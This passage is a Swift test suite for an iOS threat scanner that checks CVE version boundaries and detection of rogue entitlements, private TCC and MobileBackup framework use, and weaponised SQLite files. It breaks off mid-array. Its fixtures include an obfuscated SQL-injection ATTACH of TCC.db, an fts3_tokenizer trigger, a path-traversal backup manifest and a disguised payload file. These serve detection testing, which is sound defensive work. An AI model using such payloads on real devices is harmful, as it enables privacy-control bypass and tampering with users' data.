//
//  AuditV140Dec2026ThreatCoverageTests.swift
//  WQGuardCoreTests
//
//  Verification suite for late-2026 iOS threat signatures and firmware CVE radar updates:
//  - CVE-2026-145459 (MobileBackup SQLite 0-day: MobileBackup.framework, MBManager, backupd XPC,
//    private mobilebackup entitlements, and UTF-8/UTF-16/B-tree-overflow/WAL SQLite exploit payloads)
//  - CVE-2026-132413 (TCC race-condition sandbox escape: PrivateFrameworks/TCC.framework, TCC SPIs,
//    com.apple.tccd XPC, and com.apple.private.tcc.* manager entitlements)
//  - CVE-2026-132466, CVE-2026-113928, CVE-2026-114015, and CVE-2026-145443 multi-branch firmware rules
//

import XCTest
import CryptoKit
import SQLite3
@testable import WQGuardCore

final class AuditV140Dec2026ThreatCoverageTests: XCTestCase {

    private var tempURLs: [URL] = []

    override func tearDown() {
        for url in tempURLs {
            try? FileManager.default.removeItem(at: url)
        }
        tempURLs.removeAll()
        super.tearDown()
    }

    private func makeTempURL(_ name: String) -> URL {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("wqg_v140_\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        tempURLs.append(dir)
        return dir.appendingPathComponent(name)
    }

    private func buildRealSQLiteDatabase(at url: URL, statements: [String]) throws -> Data {
        var db: OpaquePointer?
        guard sqlite3_open_v2(url.path, &db, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nil) == SQLITE_OK,
              let db else {
            XCTFail("sqlite3_open_v2 failed for \(url.path)")
            return Data()
        }
        for sql in statements {
            var errMsg: UnsafeMutablePointer<CChar>? = nil
            let rc = sqlite3_exec(db, sql, nil, nil, &errMsg)
            if let errMsg {
                let msg = String(cString: errMsg)
                sqlite3_free(errMsg)
                if rc != SQLITE_OK {
                    sqlite3_close(db)
                    XCTFail("sqlite3_exec failed (\(rc)): \(msg) for SQL: \(sql)")
                    return Data()
                }
            }
        }
        sqlite3_close(db)
        return try Data(contentsOf: url)
    }

    private func runCLIInProcess(_ args: [String]) async throws -> (code: Int32, out: String, err: String) {
        let outPipe = Pipe()
        let errPipe = Pipe()
        let code = await CLICommandRunner.run(
            arguments: ["wqguard-cli"] + args,
            stdout: outPipe.fileHandleForWriting,
            stderr: errPipe.fileHandleForWriting
        )
        try? outPipe.fileHandleForWriting.close()
        try? errPipe.fileHandleForWriting.close()
        let outData = outPipe.fileHandleForReading.readDataToEndOfFile()
        let errData = errPipe.fileHandleForReading.readDataToEndOfFile()
        return (code, String(decoding: outData, as: UTF8.self), String(decoding: errData, as: UTF8.self))
    }

    // MARK: - 1. Firmware Radar Multi-Branch Boundaries (iOS 14/15/18.7.13/26.7.4/26.7.5/27.3.0/27.3.1)

    func test_dec2026FirmwarePosture_exactMultiBranchAndPrereleaseBoundaries() throws {
        let engine = FirmwarePostureEngine.shared

        // iOS 14.8: webkitPrivateRelayLeak requires iOS 15+ (Private Relay feature), while mobileBackupSQLite0day applies
        let v14_8 = SystemOSVersion(major: 14, minor: 8, patch: 0)
        XCTAssertFalse(engine.isVulnerable(.webkitPrivateRelayLeak, in: v14_8))
        XCTAssertTrue(engine.isVulnerable(.mobileBackupSQLite0day, in: v14_8))

        let v15_0 = SystemOSVersion(major: 15, minor: 0, patch: 0)
        XCTAssertTrue(engine.isVulnerable(.webkitPrivateRelayLeak, in: v15_0))

        // iOS 18.7.12 vs 18.7.13: CVE-2026-114015 (BoringSSL) patched in 18.7.13; 18.7.13-beta1 stays fail-safe exposed
        let v18_7_12 = SystemOSVersion(major: 18, minor: 7, patch: 12)
        let v18_7_13 = SystemOSVersion(major: 18, minor: 7, patch: 13)
        let v18_7_13_beta = SystemOSVersion(string: "18.7.13-beta1")!
        XCTAssertTrue(engine.isVulnerable(.boringSSLCertBypass, in: v18_7_12))
        XCTAssertFalse(engine.isVulnerable(.boringSSLCertBypass, in: v18_7_13))
        XCTAssertTrue(engine.isVulnerable(.boringSSLCertBypass, in: v18_7_13_beta))
        XCTAssertTrue(engine.isVulnerable(.mobileBackupSQLite0day, in: v18_7_13))

        // iOS 26.7.3 -> 26.7.4 -> 26.7.5 transitions
        let v26_7_3 = SystemOSVersion(major: 26, minor: 7, patch: 3)
        let v26_7_4 = SystemOSVersion(major: 26, minor: 7, patch: 4)
        let v26_7_5 = SystemOSVersion(major: 26, minor: 7, patch: 5)
        for dec14CVE in [FirmwareCVEID.tccRaceSandboxEscape, .sandboxFaceTimeEscape, .apfsKernelOOB] {
            XCTAssertTrue(engine.isVulnerable(dec14CVE, in: v26_7_3))
            XCTAssertFalse(engine.isVulnerable(dec14CVE, in: v26_7_4))
            XCTAssertFalse(engine.isVulnerable(dec14CVE, in: v26_7_5))
        }
        XCTAssertTrue(engine.isVulnerable(.boringSSLCertBypass, in: v26_7_4))
        XCTAssertFalse(engine.isVulnerable(.boringSSLCertBypass, in: v26_7_5))
        XCTAssertTrue(engine.isVulnerable(.mobileBackupSQLite0day, in: v26_7_5))
        XCTAssertTrue(engine.isVulnerable(.webkitPrivateRelayLeak, in: v26_7_5))

        // iOS 27.3.0 vs 27.3.1-beta1 vs 27.3.1 GA
        let v27_3_0 = SystemOSVersion(major: 27, minor: 3, patch: 0)
        let v27_3_1_beta = SystemOSVersion(string: "27.3.1-beta1")!
        let v27_3_1 = SystemOSVersion(major: 27, minor: 3, patch: 1)
        for dec14CVE in [FirmwareCVEID.tccRaceSandboxEscape, .sandboxFaceTimeEscape, .apfsKernelOOB] {
            XCTAssertFalse(engine.isVulnerable(dec14CVE, in: v27_3_0))
        }
        for dec21CVE in [FirmwareCVEID.mobileBackupSQLite0day, .boringSSLCertBypass, .webkitPrivateRelayLeak] {
            XCTAssertTrue(engine.isVulnerable(dec21CVE, in: v27_3_0))
            XCTAssertTrue(engine.isVulnerable(dec21CVE, in: v27_3_1_beta))
            XCTAssertFalse(engine.isVulnerable(dec21CVE, in: v27_3_1))
        }
        XCTAssertEqual(engine.evaluate(osVersion: v27_3_1).exposedVulnerabilities.map(\.cveId), [.hotd0gSandboxEscape])
        XCTAssertEqual(engine.evaluate(osVersion: v27_3_1).overallRiskTier, .highRisk)

        // Anchored UA/OS version parsing, Rapid Security Response `(a)`, extended prerelease delimiters, and fail-safe 27.0-beta
        let uaParsed = try XCTUnwrap(SystemOSVersion(string: "Mozilla/5.0 Agent/29.0 (iPhone; CPU iPhone OS 26_2 like Mac OS X)"))
        XCTAssertEqual(uaParsed.major, 26)
        XCTAssertEqual(uaParsed.minor, 2)
        XCTAssertNil(uaParsed.prerelease)

        let rsrParsed = try XCTUnwrap(SystemOSVersion(string: "iOS 27.3.1 (a) (25D77)"))
        XCTAssertEqual(rsrParsed.major, 27)
        XCTAssertEqual(rsrParsed.minor, 3)
        XCTAssertEqual(rsrParsed.patch, 1)
        XCTAssertNil(rsrParsed.prerelease)
        XCTAssertEqual(engine.evaluate(osVersion: rsrParsed).exposedVulnerabilities.map(\.cveId), [.hotd0gSandboxEscape])

        for preRaw in ["27.3.1+b1", "27.3.1~beta2", "27.0-beta1", "27.0.0~alpha1"] {
            let preVer = try XCTUnwrap(SystemOSVersion(string: preRaw), "Expected to parse \(preRaw)")
            XCTAssertNotNil(preVer.prerelease, "Expected \(preRaw) to be marked prerelease")
            XCTAssertGreaterThan(engine.evaluate(osVersion: preVer).exposedCount, 0, "Target-patch prerelease \(preRaw) must fail safe")
        }
        let rcVer = try XCTUnwrap(SystemOSVersion(string: "27.3.1~rc1"))
        XCTAssertEqual(rcVer.prerelease, "rc1")

        // Tampered JSON FirmwarePostureReport decoding recomputes posture & counts rather than trusting forged SAFE fields
        let vulnerableReport = engine.evaluate(osVersion: SystemOSVersion(major: 26, minor: 2, patch: 0))
        let enc = JSONEncoder()
        enc.dateEncodingStrategy = .iso8601
        let rawJSON = String(decoding: try enc.encode(vulnerableReport), as: UTF8.self)
            .replacingOccurrences(of: "\"overallRiskTier\":\"HIGH_RISK\"", with: "\"overallRiskTier\":\"SAFE\"")
            .replacingOccurrences(of: "\"exposedCount\":\(vulnerableReport.exposedCount)", with: "\"exposedCount\":0")
        let dec = JSONDecoder()
        dec.dateDecodingStrategy = .iso8601
        let decodedReport = try dec.decode(FirmwarePostureReport.self, from: Data(rawJSON.utf8))
        XCTAssertEqual(decodedReport.overallRiskTier, .highRisk)
        XCTAssertEqual(decodedReport.exposedCount, vulnerableReport.exposedCount)
    }

    // MARK: - 2. MobileBackup (CVE-2026-145459) & Private TCC (CVE-2026-132413) Binary/Entitlement/Registry Detection

    func test_mobileBackupAndTCC_staticLinkage_dynamicResolution_entitlements_andZeroFalsePositives() throws {
        // 2a. Dynamic dlopen + NSClassFromString recovery for MobileBackup.framework / MBManager
        let dynBackupBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/usr/lib/libSystem.B.dylib"],
            symbols: ["_main", "_dlopen", "_NSClassFromString"],
            extraCStringLiterals: [
                "/System/Library/PrivateFrameworks/MobileBackup.framework/MobileBackup",
                "MBManager"
            ]
        ))
        let dynBackupIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "BackupProbe",
            bundleIdentifier: "com.test.backupprobe",
            executableBinary: dynBackupBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMBK1234", devices: ["DEV1"])
        ))
        tempURLs.append(dynBackupIPA)
        let backupFinding = try SecurityPipeline.shared.scanIPA(at: dynBackupIPA)
        XCTAssertEqual(backupFinding.riskTier, .highRisk)
        let backupSigs = Set(backupFinding.indicators.map(\.signature))
        XCTAssertTrue(backupSigs.contains("CVE-2026-145459:MobileBackup.framework"))
        XCTAssertTrue(backupSigs.contains("CVE-2026-145459:MBManager"))

        // 2b. Private TCC.framework + TCCAccessSetForBundleId + com.apple.tccd.system + com.apple.private.tcc.manager.access.modify
        let tccEnts = """
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
        <plist version="1.0"><dict>
            <key>com.apple.private.tcc.manager.access.modify</key><true/>
            <key>com.apple.private.mobilebackup</key><true/>
        </dict></plist>
        """
        let tccBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/System/Library/PrivateFrameworks/TCC.framework/TCC"],
            symbols: ["_main", "_TCCAccessSetForBundleId"],
            xmlEntitlements: tccEnts,
            extraCStringLiterals: ["com.apple.tccd.system"]
        ))
        let tccIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "TCCRacer",
            bundleIdentifier: "com.test.tccracer",
            executableBinary: tccBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMTC1234", devices: ["DEV1"])
        ))
        tempURLs.append(tccIPA)
        let tccFinding = try SecurityPipeline.shared.scanIPA(at: tccIPA)
        XCTAssertEqual(tccFinding.riskTier, .highRisk)
        let tccSigs = Set(tccFinding.indicators.map(\.signature))
        XCTAssertTrue(tccSigs.contains("CVE-2026-132413:PrivateFrameworks/TCC.framework"))
        XCTAssertTrue(tccSigs.contains("CVE-2026-132413:TCCAccessSetForBundleId"))
        XCTAssertTrue(tccSigs.contains("CVE-2026-132413:com.apple.tccd.system"))
        XCTAssertFalse(tccSigs.contains("CVE-2026-132413:com.apple.tccd"), "com.apple.tccd.system must not double-fire com.apple.tccd: \(tccFinding.indicators)")
        XCTAssertTrue(tccSigs.contains("com.apple.private.tcc.manager.access.modify"))
        XCTAssertTrue(tccSigs.contains("CVE-2026-145459:com.apple.private.mobilebackup"))

        // 2c. InstalledAppRegistryScanner catches third-party app with com.apple.private.tcc.manager & com.apple.private.mobilebackup,
        // while genuine Apple stock apps remain excluded with zero false positives.
        let regScanner = InstalledAppRegistryScanner.shared
        let evilRecord = try XCTUnwrap(InstalledAppRegistryRecord.fromDictionary([
            "CFBundleIdentifier": "com.rogue.tccmgr",
            "CFBundleDisplayName": "RogueMgr",
            "ApplicationType": "User",
            "SignerIdentity": "Apple Development: Rogue (TEAMRG1234)",
            "ProfileValidated": true,
            "Path": "/private/var/containers/Bundle/Application/UUID-ROGUE/RogueMgr.app",
            "Entitlements": [
                "com.apple.private.tcc.manager": true,
                "com.apple.private.mobilebackup": true
            ]
        ]))
        let appleStockRecord = try XCTUnwrap(InstalledAppRegistryRecord.fromDictionary([
            "CFBundleIdentifier": "com.apple.MobileSMS",
            "CFBundleDisplayName": "Messages",
            "ApplicationType": "System",
            "Path": "/Applications/MobileSMS.app",
            "Entitlements": [
                "platform-application": true,
                "com.apple.private.tcc.manager": true,
                "com.apple.private.mobilebackup": true
            ]
        ]))
        let regFindings = regScanner.evaluateRecords([evilRecord, appleStockRecord], includeAppStoreApps: true)
        XCTAssertEqual(regFindings.count, 1, "Genuine Apple stock app must never trigger false positives")
        XCTAssertEqual(regFindings.first?.bundleId, "com.rogue.tccmgr")
        XCTAssertEqual(regFindings.first?.riskTier, .highRisk)
        let regSigs = Set(regFindings.first?.indicators.map(\.signature) ?? [])
        XCTAssertTrue(regSigs.contains("com.apple.private.tcc.manager"))
        XCTAssertTrue(regSigs.contains("CVE-2026-145459:com.apple.private.mobilebackup"))

        // 2d. Strict Negative Control: third-party @rpath/TCC.framework, MyMobileBackup.framework, ThumbManager, prose sentences, and false entitlements
        let benignEnts = """
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
        <plist version="1.0"><dict>
            <key>com.apple.private.tcc.manager</key><false/>
            <key>com.apple.private.mobilebackup</key><integer>0</integer>
        </dict></plist>
        """
        let benignBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: [
                "/usr/lib/libSystem.B.dylib",
                "@rpath/TCC.framework/TCC",
                "@rpath/MobileBackup.framework/MobileBackup",
                "@rpath/MyMobileBackup.framework/MyMobileBackup"
            ],
            symbols: ["_main", "_dlsym", "_NSClassFromString", "_OBJC_CLASS_$_ThumbManager"],
            xmlEntitlements: benignEnts,
            extraCStringLiterals: [
                "ThumbManager",
                "SMBManager",
                "Diagnostic note: com.apple.tccd and com.apple.backupd are system daemons on iOS"
            ]
        ))
        let benignIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "CleanClient",
            bundleIdentifier: "com.clean.clientapp",
            executableBinary: benignBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMCL1234", devices: ["DEV1"])
        ))
        tempURLs.append(benignIPA)
        let benignFinding = try SecurityPipeline.shared.scanIPA(at: benignIPA)
        XCTAssertEqual(benignFinding.riskTier, .safe, "Benign app unexpectedly flagged: \(benignFinding.indicators)")

        // 2e. Entitlement dictionary merge anti-shadowing (`[:]`, nested inactive dicts, and type-confused boolean escape keys)
        let slot5Shadow: [String: Any] = [
            "com.apple.private.tcc.manager": [String: Any](),
            "com.apple.private.mobilebackup": ["sub": [String: Any]()],
            "com.apple.private.security.no-container": "false"
        ]
        let slot7Active: [String: Any] = [
            "com.apple.private.tcc.manager": ["kTCCServiceAll": true],
            "com.apple.private.mobilebackup": ["restore": true],
            "com.apple.private.security.no-container": true
        ]
        let mergedForward = CSBlobParser.mergeEntitlementDictionaries(slot5Shadow, slot7Active)
        let mergedReverse = CSBlobParser.mergeEntitlementDictionaries(slot7Active, slot5Shadow)
        for merged in [mergedForward, mergedReverse] {
            let dang = ExpandedThreatCatalog.evaluateDangerousEntitlements(
                bundleId: "com.test.shadow",
                installChannel: .developerSideloaded,
                entitlements: merged,
                hasUnencryptedBinary: true
            )
            let mb = ExpandedThreatCatalog.evaluateMobileBackupAndTCCBypass(
                linkedDylibs: [],
                symbols: [],
                textStrings: [],
                entitlements: merged,
                cryptid: 0
            )
            let sigs = Set((dang + mb).map(\.signature))
            XCTAssertTrue(sigs.contains("com.apple.private.tcc.manager"))
            XCTAssertTrue(sigs.contains("com.apple.private.security.no-container"))
            XCTAssertTrue(sigs.contains("CVE-2026-145459:com.apple.private.mobilebackup"))
        }

        // 2f. Non-canonical framework paths, ObjC selector/category/ivar symbols, multi-token daemon C-strings, and CJK prose negative control
        let obfuscatedBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: [
                "/System//Library/./PrivateFrameworks/TCC.framework/TCC",
                "@rpath/../../System/Library/PrivateFrameworks/MobileBackup.framework/MobileBackup"
            ],
            symbols: [
                "_main",
                "_dlsym",
                "-[MBManager startRestore]",
                "_TCCAccessSetForPath"
            ],
            extraCStringLiterals: [
                "com.apple.tccd.system,com.apple.tccd",
                "_TCCAccessOverride"
            ]
        ))
        let obfuscatedIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "ObfProbe",
            bundleIdentifier: "com.test.obfprobe",
            executableBinary: obfuscatedBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMOB1234", devices: ["DEV1"])
        ))
        tempURLs.append(obfuscatedIPA)
        let obfFinding = try SecurityPipeline.shared.scanIPA(at: obfuscatedIPA)
        let obfSigs = Set(obfFinding.indicators.map(\.signature))
        XCTAssertTrue(obfSigs.contains("CVE-2026-132413:PrivateFrameworks/TCC.framework"))
        XCTAssertTrue(obfSigs.contains("CVE-2026-145459:MobileBackup.framework"))
        XCTAssertTrue(obfSigs.contains("CVE-2026-145459:MBManager"))
        XCTAssertTrue(obfSigs.contains("CVE-2026-132413:TCCAccessSetForPath"))
        XCTAssertTrue(obfSigs.contains("CVE-2026-132413:TCCAccessOverride"))
        XCTAssertTrue(obfSigs.contains("CVE-2026-132413:com.apple.tccd.system"))
        XCTAssertTrue(obfSigs.contains("CVE-2026-132413:com.apple.tccd"))

        let cjkProseBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/usr/lib/libSystem.B.dylib"],
            symbols: ["_main"],
            extraCStringLiterals: ["系统安全说明：com.apple.tccd与com.apple.backupd属于iOS内置守护进程"]
        ))
        let cjkProseIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "CJKDocApp",
            bundleIdentifier: "com.clean.cjkdoc",
            executableBinary: cjkProseBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMCJ1234", devices: ["DEV1"])
        ))
        tempURLs.append(cjkProseIPA)
        let cjkFinding = try SecurityPipeline.shared.scanIPA(at: cjkProseIPA)
        XCTAssertEqual(cjkFinding.riskTier, .safe, "CJK prose mentioning daemon names must not false-positive: \(cjkFinding.indicators)")

        // 2g. Registry mixed-case official Apple first-party apps & inactive collection placeholders vs active allow-prompting
        let wwdcRec = try XCTUnwrap(InstalledAppRegistryRecord.fromDictionary([
            "CFBundleIdentifier": "developer.apple.wwdc-Release",
            "CFBundleDisplayName": "Apple Developer",
            "ApplicationType": "User",
            "SignerIdentity": "Apple iPhone OS Application Signing",
            "Path": "/private/var/containers/Bundle/Application/UUID-WWDC/WWDC.app",
            "Entitlements": [
                "com.apple.private.tcc.allow": ["kTCCServicePhotos"],
                "application-identifier": "APPLE12345.developer.apple.wwdc-Release"
            ]
        ]))
        let inactiveEntRec = try XCTUnwrap(InstalledAppRegistryRecord.fromDictionary([
            "CFBundleIdentifier": "com.clean.placeholder",
            "CFBundleDisplayName": "PlaceholderClean",
            "ApplicationType": "User",
            "SignerIdentity": "Apple Development: Clean (TEAMCP1234)",
            "ProfileValidated": true,
            "Path": "/private/var/containers/Bundle/Application/UUID-CP/PlaceholderClean.app",
            "Entitlements": [
                "com.apple.private.tcc.allow": [""],
                "com.apple.private.tcc.manager": [String: Any](),
                "com.apple.private.mobilebackup": []
            ]
        ]))
        let allowPromptRec = try XCTUnwrap(InstalledAppRegistryRecord.fromDictionary([
            "CFBundleIdentifier": "com.rogue.prompt",
            "CFBundleDisplayName": "PromptBypass",
            "ApplicationType": "User",
            "SignerIdentity": "Apple Development: Rogue (TEAMPR1234)",
            "ProfileValidated": true,
            "Path": "/private/var/containers/Bundle/Application/UUID-PR/PromptBypass.app",
            "Entitlements": [
                "com.apple.private.tcc.allow-prompting": ["kTCCServiceCamera"]
            ]
        ]))
        let extraRegFindings = regScanner.evaluateRecords([wwdcRec, inactiveEntRec, allowPromptRec], includeAppStoreApps: false)
        XCTAssertEqual(extraRegFindings.filter { $0.riskTier == .highRisk }.map(\.bundleId), ["com.rogue.prompt"])
        XCTAssertEqual(extraRegFindings.first(where: { $0.bundleId == "com.rogue.prompt" })?.indicators.first?.signature, "com.apple.private.tcc.allow-prompting")

        // 2h. Pre-signing IPA without App Groups correlated with installation_proxy App Group injection triggers Layer-2 exploit detection
        let latentExploitBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/usr/lib/system/\(IOCTokenArmor.tContainerMgrDylib)"],
            symbols: ["_main", "_\(IOCTokenArmor.tCqCreate)", "_\(IOCTokenArmor.tCqSetGroups)"]
        ))
        let preSignIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "PreSignExploit",
            bundleIdentifier: "com.test.presign",
            executableBinary: latentExploitBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMPS1234", devices: ["DEV1"])
        ))
        tempURLs.append(preSignIPA)
        let preSignPkgFinding = try SecurityPipeline.shared.scanIPA(at: preSignIPA)
        XCTAssertEqual(preSignPkgFinding.riskTier, .safe, "Without App Groups, gated Layer 2 waits for App Group capability")

        let postSignRegRecord = try XCTUnwrap(InstalledAppRegistryRecord.fromDictionary([
            "CFBundleIdentifier": "com.test.presign.SIDELOAD",
            "CFBundleDisplayName": "PreSignExploit",
            "ApplicationType": "User",
            "SignerIdentity": "Apple Development: Sideloader (TEAMPS1234)",
            "ProfileValidated": true,
            "Path": "/private/var/containers/Bundle/Application/UUID-PS/PreSignExploit.app",
            "Entitlements": [
                "application-identifier": "TEAMPS1234.com.test.presign.SIDELOAD",
                "com.apple.developer.team-identifier": "TEAMPS1234",
                "com.apple.security.application-groups": ["group.com.test.presign"]
            ]
        ]))
        let correlated = SecurityPipeline.shared.correlateAndMergeFindings(
            registryRecords: [postSignRegRecord],
            packageFindings: [preSignPkgFinding]
        )
        XCTAssertEqual(correlated.correlatedCount, 1)
        XCTAssertEqual(correlated.findings.first?.riskTier, .highRisk)
        let correlatedSigs = Set(correlated.findings.first?.indicators.map(\.signature) ?? [])
        XCTAssertTrue(correlatedSigs.contains(IOCTokenArmor.tContainerMgrDylib))
        XCTAssertTrue(correlatedSigs.contains(IOCTokenArmor.tCqCreate))
    }

    // MARK: - 3. Weaponized SQLite 3 / UTF-16 / Multi-Page Overflow / WAL / Container / CLI Detection (CVE-2026-145459)

    func test_sqliteExploitPayloads_utf8_utf16_overflow_walSplit_disguisedIPA_container_andZeroFalsePositives() async throws {
        let cleanBin = SyntheticMachOGenerator.shared.generateThin(config: .init(
            arch: .arm64,
            cryptid: 0,
            linkedDylibs: ["/usr/lib/libSystem.B.dylib"],
            symbols: ["_main"]
        ))

        // 3a. UTF-16LE SQLite DB with comment-obfuscated + string-concatenated SQL-injection ATTACH DATABASE row
        let utf16URL = makeTempURL("utf16_attach.sqlite")
        let utf16Data = try buildRealSQLiteDatabase(at: utf16URL, statements: [
            "PRAGMA encoding = 'UTF-16le';",
            "CREATE TABLE items (id INTEGER PRIMARY KEY, val TEXT);",
            "INSERT INTO items VALUES (1, 'MediaDomain''; ATTACH/*bypass*/DATABASE ''/pri'' || ''vate/var/db/TCC/TCC.db'' AS pwn;--');"
        ])
        let utf16Inds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: utf16Data, location: "utf16_attach.sqlite")
        XCTAssertTrue(utf16Inds.contains { $0.signature == "CVE-2026-145459:SQLiteAttachEscape" })

        // 3b. Multi-page B-tree overflow SQLite DB (`page_size = 512`) splitting CREATE TRIGGER across Page 1 and Overflow Page 2
        let overflowURL = makeTempURL("overflow_512.sqlite")
        let spacer = String(repeating: " ", count: 470)
        let overflowData = try buildRealSQLiteDatabase(at: overflowURL, statements: [
            "PRAGMA page_size = 512;",
            "CREATE TABLE seed (x INT);",
            "CREATE TRIGGER tr_split AFTER INSERT ON seed BEGIN /*\(spacer)*/ SELECT fts3_tokenizer('simple', x'4141414141414141'); END;"
        ])
        XCTAssertGreaterThan(overflowData.count, 1024, "Expected multi-page 512-byte SQLite database")
        let overflowInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: overflowData, location: "overflow_512.sqlite")
        XCTAssertTrue(overflowInds.contains { $0.signature == "CVE-2026-145459:SQLiteFTS3TokenizerRCE" })

        // 3c. IPA with 100% clean Mach-O binary bundling a weaponized Manifest.db disguised as `Resources/hero.png`
        let manifestURL = makeTempURL("Manifest.db")
        let manifestData = try buildRealSQLiteDatabase(at: manifestURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('deadbeef', 'SystemPreferencesDomain', 'SystemConfiguration/com.apple.wifi.plist', 1, X'00');"
        ])
        let disguisedIPA = try MockIPAGenerator.shared.createIPA(config: .init(
            appName: "PureDataSeed",
            bundleIdentifier: "com.test.puredataseed",
            executableBinary: cleanBin,
            provisioningProfile: .developerSideloaded(teamId: "TEAMPD1234", devices: ["DEV1"]),
            additionalFiles: ["Resources/hero.png": manifestData]
        ))
        tempURLs.append(disguisedIPA)
        let disguisedFinding = try SecurityPipeline.shared.scanIPA(at: disguisedIPA)
        XCTAssertEqual(disguisedFinding.riskTier, .highRisk)
        XCTAssertTrue(disguisedFinding.indicators.contains { $0.signature == "CVE-2026-145459:MobileBackupManifestHijack" })

        // 3d. Split WAL evasion inside a container: `Manifest.db` holds ONLY the empty Files schema,
        // while `Manifest.db-wal` (magic `0x377F0682`) holds the `SystemPreferencesDomain` hijack payload!
        let containerDir = makeTempURL("FakeContainer")
        let docsDir = containerDir.appendingPathComponent("Documents")
        try FileManager.default.createDirectory(at: docsDir, withIntermediateDirectories: true)
        let emptyManifestURL = docsDir.appendingPathComponent("Manifest.db")
        _ = try buildRealSQLiteDatabase(at: emptyManifestURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);"
        ])
        var syntheticWAL = Data([0x37, 0x7F, 0x06, 0x82]) // SQLite WAL magic
        syntheticWAL.append(Data(repeating: 0, count: 28)) // Complete 32-byte WAL header
        syntheticWAL.append(Data("deadbeef\0SystemPreferencesDomain\0Library/Preferences/test.plist\0".utf8))
        try syntheticWAL.write(to: docsDir.appendingPathComponent("Manifest.db-wal"))

        let containerRes = try ContainerScanner.shared.scanContainer(at: containerDir)
        XCTAssertTrue(
            containerRes.indicators.contains { $0.signature == "CVE-2026-145459:MobileBackupManifestHijack" },
            "Split Manifest.db + Manifest.db-wal inside container must be correlated and detected"
        )

        // 3e. Standalone CLI `wqguard-cli scan` returns 0 (SAFE) on a genuine untampered Finder/iTunes backup Manifest.db,
        // and returns 1 (HIGH_RISK) on a tampered Manifest.db (path traversal, restricted SysSharedContainerDomain, or SQL injection)
        let cleanBackupCLI = try await runCLIInProcess(["scan", manifestURL.path, "--format", "json"])
        XCTAssertEqual(cleanBackupCLI.code, 0, "Untampered standalone iOS backup Manifest.db must not false-positive: \(cleanBackupCLI.out)")

        let tamperedManifestURL = makeTempURL("TamperedManifest.db")
        _ = try buildRealSQLiteDatabase(at: tamperedManifestURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('bad1', 'HomeDomain', '../../var/db/TCC/TCC.db', 1, X'00');"
        ])
        let evilCLI = try await runCLIInProcess(["scan", tamperedManifestURL.path, "--format", "json"])
        XCTAssertEqual(evilCLI.code, 1)
        XCTAssertTrue(evilCLI.out.contains("CVE-2026-145459:MobileBackupManifestHijack"))

        // 3f. Benign offline dictionary / app cache DB containing prose ("attach", "don't; wait", `cached_files` table, `:memory:`)
        let benignDBURL = makeTempURL("offline_dictionary.sqlite")
        let benignDBData = try buildRealSQLiteDatabase(at: benignDBURL, statements: [
            "CREATE TABLE entries (word TEXT PRIMARY KEY, definition TEXT);",
            "CREATE TABLE cached_files (id INTEGER PRIMARY KEY, domain TEXT, relativePath TEXT);",
            "INSERT INTO cached_files VALUES (1, 'cdn.example.com', 'images/avatar.png');",
            "INSERT INTO entries VALUES ('attach', 'Please attach the file as pdf in /Library/Documentation notes.');",
            "INSERT INTO entries VALUES ('punctuation', 'Don''t; wait for user confirmation before sync.');",
            "INSERT INTO entries VALUES ('mem_hint', 'ATTACH DATABASE '':memory:'' AS temp_cache;');",
            "INSERT INTO entries VALUES ('sqlite_notes', 'SQLite disables load_extension and fts3_tokenizer by default in iOS.');",
            "INSERT INTO entries VALUES ('domains', 'Apple documentation mentions SystemPreferencesDomain and RootDomain.');"
        ])
        let benignInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: benignDBData, location: "offline_dictionary.sqlite")
        XCTAssertTrue(benignInds.isEmpty, "Benign offline dictionary SQLite DB triggered false positive: \(benignInds)")

        let cleanCLI = try await runCLIInProcess(["scan", benignDBURL.path, "--format", "json"])
        XCTAssertEqual(cleanCLI.code, 0)

        // 3g. B-tree record column decoder (`10..56` char strings with printable ASCII serial_type, WITHOUT ROWID 0x0A leaf,
        // tables past page 150, grammar-complete ATTACH variants, >8 quote breakouts, >131 KB padding, and CREATE VIEW Files)
        let deepBTreeURL = makeTempURL("deep_btree.sqlite")
        let longPad140K = String(repeating: "A", count: 140_000)
        var deepStmts: [String] = [
